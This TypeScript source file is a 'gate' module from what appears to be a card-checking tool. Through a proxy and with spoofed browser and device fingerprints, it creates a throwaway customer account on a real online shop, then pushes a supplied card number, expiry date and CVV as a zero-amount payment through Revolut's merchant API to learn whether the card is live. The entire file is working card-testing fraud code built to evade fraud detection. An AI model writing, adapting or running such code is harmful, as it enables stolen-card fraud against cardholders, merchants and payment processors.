import type { GateModule } from "@/models/gate";
import { classifyReason, responses } from "@/gates/revolut/responses";

const site = "https://www.tomwolfe.co.uk";
const merchantMgmt = "https://merchant-mgmt.revolut.com";
const merchantApi = "https://merchant.revolut.com";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const deviceId = "51be1a06-42fa-5860-ac73-49264701f399";
const kountSessionId = "3525328d2f3e4ed3b5d85254ca45708e";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function randomEmail(): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let local = "";
  for (let index = 0; index < 10; index += 1) {
    local += alphabet[Math.floor(Math.random() * alphabet.length)];
  }
  return `${local}@gmail.com`;
}

export const gate: GateModule = {
  command: "rvl",
  category: "auth",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const accountResponse = await proxiedFetch(`${site}/account/`, {
        headers: browserHeaders(),
        redirect: "follow",
      });
      mergeCookies(jar, accountResponse.headers);
      const accountHtml = await accountResponse.text();
      const registerNonce =
        accountHtml.match(/name="woocommerce-register-nonce"[^>]*value="([^"]+)"/)?.[1] ?? "";
      if (!registerNonce) {
        return responses.error("Register nonce missing");
      }

      const email = randomEmail();
      const password = "Ntyc87RyR7LeH4K";

      const registerForm = new URLSearchParams();
      registerForm.set("email", email);
      registerForm.set("password", password);
      registerForm.set("mailchimp_woocommerce_newsletter", "1");
      registerForm.set("woocommerce-register-nonce", registerNonce);
      registerForm.set("_wp_http_referer", "/account/");
      registerForm.set("register", "Register");

      const registerResponse = await proxiedFetch(`${site}/account/`, {
        method: "POST",
        headers: browserHeaders({
          "content-type": "application/x-www-form-urlencoded",
          origin: site,
          referer: `${site}/account/`,
          cookie: cookieHeader(jar),
        }),
        body: registerForm.toString(),
        redirect: "manual",
      });
      mergeCookies(jar, registerResponse.headers);
      await registerResponse.text();

      const editResponse = await proxiedFetch(`${site}/account/edit-account/`, {
        headers: browserHeaders({ cookie: cookieHeader(jar) }),
        redirect: "follow",
      });
      mergeCookies(jar, editResponse.headers);
      const editHtml = await editResponse.text();
      const saveNonce =
        editHtml.match(/name="save-account-details-nonce"[^>]*value="([^"]+)"/)?.[1] ?? "";

      const saveForm = new URLSearchParams();
      saveForm.set("account_first_name", "royo");
      saveForm.set("account_last_name", "almo");
      saveForm.set("account_display_name", "darkcheck");
      saveForm.set("account_email", email);
      saveForm.set("password_current", "");
      saveForm.set("password_1", "");
      saveForm.set("password_2", "");
      saveForm.set("mailchimp_woocommerce_is_subscribed_radio", "1");
      saveForm.set("save-account-details-nonce", saveNonce);
      saveForm.set("_wp_http_referer", "/account/edit-account/");
      saveForm.set("save_account_details", "Save changes");
      saveForm.set("action", "save_account_details");

      const saveResponse = await proxiedFetch(`${site}/account/edit-account/`, {
        method: "POST",
        headers: browserHeaders({
          "content-type": "application/x-www-form-urlencoded",
          origin: site,
          referer: `${site}/account/edit-account/`,
          cookie: cookieHeader(jar),
        }),
        body: saveForm.toString(),
        redirect: "follow",
      });
      mergeCookies(jar, saveResponse.headers);
      await saveResponse.text();

      const addPmResponse = await proxiedFetch(`${site}/account/add-payment-method/`, {
        headers: browserHeaders({ cookie: cookieHeader(jar) }),
        redirect: "follow",
      });
      mergeCookies(jar, addPmResponse.headers);
      const addPmHtml = await addPmResponse.text();
      const publicId =
        addPmHtml.match(/data-public-id="([0-9a-f-]{36})"/)?.[1] ?? "";
      if (!publicId) {
        return responses.error("Revolut order not found");
      }

      const orderResponse = await proxiedFetch(`${merchantMgmt}/orders/token/${publicId}`, {
        headers: {
          accept: "*/*",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          origin: merchantApi,
          pragma: "no-cache",
          referer: `${merchantApi}/`,
          "revolut-client-version": "0.2.0",
          "revolut-device-id": deviceId,
          "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
          "sec-ch-ua-mobile": "?0",
          "sec-ch-ua-platform": '"Windows"',
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-site",
          "user-agent": userAgent,
        },
      });
      const orderText = await orderResponse.text();
      let orderPayload: unknown;
      try {
        orderPayload = JSON.parse(orderText) as unknown;
      } catch {
        return responses.error("Invalid Revolut order response");
      }
      const orderRecord =
        orderPayload && typeof orderPayload === "object"
          ? (orderPayload as Record<string, unknown>)
          : {};
      const customerId =
        typeof orderRecord.customerId === "string" ? orderRecord.customerId : "";
      if (!customerId) {
        return responses.error("Revolut customer missing");
      }

      const paymentResponse = await proxiedFetch(
        `${merchantApi}/api/public/orders/${publicId}/payments`,
        {
          method: "POST",
          headers: {
            accept: "application/json",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "content-type": "application/json",
            origin: merchantApi,
            pragma: "no-cache",
            referer: `${merchantApi}/`,
            "revolut-api-version": "2025-06-04",
            "revolut-client-version": "0.2.0",
            "revolut-device-id": deviceId,
            "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "user-agent": userAgent,
          },
          body: JSON.stringify({
            payment_method: {
              type: "card",
              number: card.number,
              expiry_month: card.month,
              expiry_year: card.year,
              cvv: card.cvv,
              kount_session_id: kountSessionId,
              cardholder_name: "royo almo",
              save_for: "MERCHANT",
              environment: {
                type: "browser",
                color_depth: 24,
                screen_width: 1536,
                screen_height: 864,
                java_enabled: false,
                time_zone_utc_offset: -330,
                challenge_window_width: 390,
                browser_url: `${site}/account/add-payment-method/`,
                referrer_url: site,
              },
            },
            customer: { type: "existing", id: customerId },
            amount: 0,
            channel: "WEB_SDK",
          }),
        },
      );
      const paymentText = await paymentResponse.text();
      let paymentPayload: unknown;
      try {
        paymentPayload = JSON.parse(paymentText) as unknown;
      } catch {
        return responses.error("Invalid Revolut payment response");
      }
      const paymentRecord =
        paymentPayload && typeof paymentPayload === "object"
          ? (paymentPayload as Record<string, unknown>)
          : {};
      const paymentToken =
        typeof paymentRecord.token === "string" ? paymentRecord.token : "";
      if (!paymentToken) {
        return classifyReason(
          typeof paymentRecord.reason === "string" ? paymentRecord.reason : paymentText,
        );
      }

      let state = typeof paymentRecord.state === "string" ? paymentRecord.state : "pending";
      let reason = typeof paymentRecord.reason === "string" ? paymentRecord.reason : "";

      for (let attempt = 0; attempt < 8 && state === "pending"; attempt += 1) {
        await new Promise((resolve) => setTimeout(resolve, 1500));
        const statusResponse = await proxiedFetch(
          `${merchantApi}/api/public/payments/${paymentToken}`,
          {
            headers: {
              accept: "application/json",
              "accept-language": "en-US,en;q=0.9",
              "cache-control": "no-cache",
              pragma: "no-cache",
              referer: `${merchantApi}/`,
              "revolut-api-version": "2025-06-04",
              "revolut-client-version": "0.2.0",
              "revolut-device-id": deviceId,
              "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
              "sec-ch-ua-mobile": "?0",
              "sec-ch-ua-platform": '"Windows"',
              "sec-fetch-dest": "empty",
              "sec-fetch-mode": "cors",
              "sec-fetch-site": "same-origin",
              "user-agent": userAgent,
            },
          },
        );
        const statusText = await statusResponse.text();
        let statusPayload: unknown;
        try {
          statusPayload = JSON.parse(statusText) as unknown;
        } catch {
          break;
        }
        const statusRecord =
          statusPayload && typeof statusPayload === "object"
            ? (statusPayload as Record<string, unknown>)
            : {};
        state = typeof statusRecord.state === "string" ? statusRecord.state : state;
        reason = typeof statusRecord.reason === "string" ? statusRecord.reason : reason;
      }

      if (state === "completed" || state === "authorised" || state === "captured") {
        return responses.approved("Card Added");
      }
      if (state === "authentication_challenge") {
        return responses.approved("Authentication Required");
      }
      if (reason) {
        return classifyReason(reason);
      }
      return responses.declined("Declined");
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
